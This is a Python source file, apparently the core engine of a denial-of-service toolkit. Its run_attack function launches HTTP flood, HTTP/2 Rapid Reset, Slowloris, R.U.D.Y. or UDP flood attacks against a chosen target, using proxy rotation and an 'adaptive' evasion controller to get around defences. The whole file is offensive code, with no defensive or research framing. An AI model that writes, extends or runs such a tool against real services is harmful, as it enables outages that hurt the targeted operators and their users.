# core/engine.py
import asyncio
import threading

from core.stats import Stats
from evasion.adaptive import AdaptiveController
from evasion.proxy_rotator import ProxyRotator


def run_attack(args):
    stats = Stats()
    rotator = ProxyRotator(args.proxy_file)
    adaptive = AdaptiveController()

    reporter = threading.Thread(target=stats.report, daemon=True)
    reporter.start()

    try:
        if args.method == "http":
            from methods.http_flood import http_flood

            asyncio.run(
                http_flood(
                    args.target,
                    args.duration,
                    args.connections,
                    rotator,
                    adaptive,
                    stats,
                )
            )

        elif args.method == "rapidreset":
            from methods.rapid_reset import rapid_reset

            rapid_reset(
                args.target,
                args.port,
                args.duration,
                args.connections,
                stats,
            )

        elif args.method == "slowloris":
            from methods.slowloris import slowloris

            asyncio.run(
                slowloris(
                    args.target,
                    args.port,
                    args.duration,
                    args.connections,
                    stats,
                )
            )

        elif args.method == "rudy":
            from methods.rudy import rudy

            asyncio.run(
                rudy(
                    args.target,
                    args.port,
                    args.duration,
                    args.connections,
                    stats,
                )
            )

        elif args.method == "udp":
            from methods.udp_flood import udp_flood

            udp_flood(
                args.target,
                args.port,
                args.duration,
                args.connections,
                stats,
            )

    except KeyboardInterrupt:
        print("\n[!] stopped by user")

    finally:
        stats.stop()
        reporter.join(timeout=3)